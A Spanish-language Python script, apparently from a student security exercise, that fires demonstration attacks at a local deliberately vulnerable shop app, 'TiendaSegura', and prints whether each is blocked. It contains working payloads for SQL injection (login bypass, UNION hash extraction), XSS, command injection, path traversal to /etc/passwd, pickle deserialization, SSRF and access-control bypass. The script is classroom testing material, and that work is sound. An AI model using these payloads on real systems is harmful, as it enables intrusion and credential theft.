"""
Batería de ataques de demostración contra TU instancia local de TiendaSegura
(versión vulnerable o corregida). Imprime cada ataque con su respuesta y un
veredicto, para tomar los Pantallazos 8, 9 y 13 con una sola ejecución.

Solo funciona contra localhost. Requiere Python 3.10+ (sin librerías externas).

    py scripts\\demo_ataques.py                    # Windows
    python3 scripts/demo_ataques.py                # Mac / Linux
    py scripts\\demo_ataques.py --usuario dan.quirozv --correo dan.quirozv@duocuc.cl
"""
import argparse
import base64
import http.cookiejar
import os
import pickle
import re
import subprocess
import sys
import urllib.error
import urllib.parse
import urllib.request

LOCALES = {"localhost", "127.0.0.1", "::1", "tiendasegura"}


class SinRedireccion(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def nuevo_cliente():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), SinRedireccion())


def pedir(cli, url, datos=None):
    req = urllib.request.Request(url, data=urllib.parse.urlencode(datos).encode() if datos is not None else None)
    try:
        with cli.open(req, timeout=15) as r:
            return r.status, r.read().decode(errors="ignore"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="ignore"), dict(e.headers)
    except urllib.error.URLError as e:
        sys.exit(f"No se pudo conectar a {url}: {e.reason}\n¿Está corriendo la aplicación (docker compose up -d --build app)?")


def con_csrf(cli, base, ruta, datos):
    _, html, _ = pedir(cli, base + "/login")
    m = re.search(r'name="csrf_token" value="([0-9a-f]+)"', html)
    if m:
        datos = {**datos, "csrf_token": m.group(1)}
    return pedir(cli, base + ruta, datos)


def texto_corto(html, n=160):
    plano = re.sub(r"<[^>]+>", " ", html)
    return re.sub(r"\s+", " ", plano).strip()[:n]


RESULTADOS = []


def veredicto(nombre, codigo, cuerpo, vulnerable, detalle=""):
    estado = "VULNERABLE" if vulnerable else "BLOQUEADO"
    RESULTADOS.append((nombre, estado))
    print(f"   Respuesta : HTTP {codigo}  {texto_corto(cuerpo)}")
    if detalle:
        print(f"   Evidencia : {detalle}")
    print(f"   >>> {estado}\n")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://localhost:5000")
    ap.add_argument("--usuario", default="dan.quirozv")
    ap.add_argument("--correo", default="dan.quirozv@duocuc.cl")
    a = ap.parse_args()
    base = a.url.rstrip("/")
    if urllib.parse.urlparse(base).hostname not in LOCALES:
        sys.exit("Por seguridad este script solo funciona contra instancias locales.")
    try:
        sys.stdout.reconfigure(encoding="utf-8")
    except Exception:
        pass

    print("=" * 78)
    print(f" DEMOSTRACIÓN DE ATAQUES - TiendaSegura ({base})")
    print(f" Ejecutado por: {a.usuario} <{a.correo}>")
    _, _, cab = pedir(nuevo_cliente(), base + "/")
    version = "CORREGIDA (tiene cabeceras de seguridad)" if "Content-Security-Policy" in cab else "VULNERABLE (sin cabeceras de seguridad)"
    print(f" Versión detectada: {version}")
    print("=" * 78 + "\n")

    anon = nuevo_cliente()
    n = 0

    def titulo(t):
        nonlocal n
        n += 1
        print(f"[{n:02d}] {t}")

    titulo("SQL Injection en el login: usuario  admin' --")
    c, b, h = con_csrf(anon, base, "/login", {"usuario": "admin' --", "password": "x"})
    veredicto("SQLi login", c, b, c == 302 and "/perfil" in h.get("Location", ""), f"Location: {h.get('Location', '-')}")

    titulo("SQL Injection UNION en /buscar (extrae usuarios y hashes)")
    c, b, _ = pedir(anon, base + "/buscar?q=" + urllib.parse.quote("zzz' UNION SELECT usuario, password FROM usuarios --"))
    veredicto("SQLi buscar", c, b, "jperez" in re.sub(r"^.*<ul>", "", b, flags=re.S))

    titulo("XSS reflejado: /buscar?q=<script>alert(1)</script>")
    c, b, _ = pedir(anon, base + "/buscar?q=" + urllib.parse.quote("<script>alert(1)</script>"))
    veredicto("XSS reflejado", c, b, "<script>alert(1)</script>" in b, "El script llega sin escapar al HTML" if "<script>alert(1)</script>" in b else "Se muestra como texto (&lt;script&gt;)")

    titulo("XSS almacenado: comentario con <img onerror>")
    con_csrf(anon, base, "/comentarios", {"autor": "demo", "texto": "<img src=x onerror=alert(1)>"})
    c, b, _ = pedir(anon, base + "/comentarios")
    veredicto("XSS almacenado", c, b, "<img src=x onerror" in b)

    titulo("IDOR: /perfil/1 sin iniciar sesión (datos del administrador)")
    c, b, h = pedir(anon, base + "/perfil/1")
    veredicto("IDOR sin sesión", c, b, c == 200 and "Tarjeta" in b, f"Location: {h.get('Location', '-')}" if c == 302 else "")

    titulo("Inyección de comandos: /diagnostico?host=127.0.0.1; echo INYECCION_OK")
    c, b, h = pedir(anon, base + "/diagnostico?host=" + urllib.parse.quote("127.0.0.1; echo INYECCION_OK"))
    veredicto("Inyección de comandos", c, b, "INYECCION_OK" in b)

    titulo("Path traversal: /factura?archivo=../../../../../../../../etc/passwd")
    c, b, _ = pedir(anon, base + "/factura?archivo=" + urllib.parse.quote("../../../../../../../../etc/passwd"))
    veredicto("Path traversal", c, b, "root:" in b)

    class P:
        def __reduce__(self):
            return (os.getcwd, ())

    titulo("Deserialización insegura: /preferencias con objeto pickle (payload inocuo)")
    carga = base64.b64encode(pickle.dumps(P())).decode()
    c, b, _ = con_csrf(anon, base, "/preferencias", {"datos": carga})
    veredicto("pickle", c, b, "Preferencias importadas" in b and "/" in texto_corto(b, 200).split("importadas:")[-1][:3])

    titulo("SSRF: /vista-previa?url=http://127.0.0.1:5000/api/pagos/config")
    c, b, _ = pedir(anon, base + "/vista-previa?url=" + urllib.parse.quote("http://127.0.0.1:5000/api/pagos/config"))
    veredicto("SSRF", c, b, "sk_live" in b)

    titulo("Control de acceso roto: /admin/usuarios?rol=admin")
    c, b, _ = pedir(anon, base + "/admin/usuarios?rol=admin")
    veredicto("Admin por parámetro", c, b, c == 200 and "Usuarios" in b)

    titulo("Secreto expuesto: /api/pagos/config")
    c, b, _ = pedir(anon, base + "/api/pagos/config")
    veredicto("API key expuesta", c, b, "sk_live" in b)

    # --- Con una sesión de cliente (jperez) ---
    cli = nuevo_cliente()
    con_csrf(cli, base, "/login", {"usuario": "jperez", "password": "123456"})
    titulo("Con sesión de cliente (jperez): leer el perfil del administrador /perfil/1")
    c, b, _ = pedir(cli, base + "/perfil/1")
    veredicto("IDOR con sesión", c, b, c == 200 and "admin" in b.lower() and "Tarjeta" in b)

    titulo("Con sesión de cliente: path traversal en /factura")
    c, b, _ = pedir(cli, base + "/factura?archivo=" + urllib.parse.quote("../../../../../../../../etc/passwd"))
    veredicto("Path traversal con sesión", c, b, "root:" in b)

    titulo("Con sesión de cliente: factura de otro usuario (factura_1.txt)")
    c, b, _ = pedir(cli, base + "/factura?archivo=factura_1.txt")
    veredicto("Factura ajena", c, b, c == 200 and "Factura" in b)

    print("=" * 78)
    print(" RESUMEN")
    for nombre, estado in RESULTADOS:
        print(f"   {estado:<11} {nombre}")
    vul = sum(1 for _, e in RESULTADOS if e == "VULNERABLE")
    print(f"\n   {vul} vulnerables / {len(RESULTADOS) - vul} bloqueadas de {len(RESULTADOS)} pruebas")
    print("=" * 78)

    try:
        print("\n--- docker logs tiendasegura (últimas líneas con credenciales o eventos) ---")
        r = subprocess.run(["docker", "logs", "tiendasegura", "--tail", "400"], capture_output=True, text=True, timeout=20, check=False)
        lineas = [l for l in (r.stdout + r.stderr).splitlines() if "password=" in l or "EVENTO_SEGURIDAD" in l]
        for l in lineas[-8:] or ["(no hay líneas con password= ni EVENTO_SEGURIDAD)"]:
            print(l[:200])
    except Exception:
        print("(No se pudo ejecutar 'docker logs'; ejecútalo a mano)")


if __name__ == "__main__":
    main()
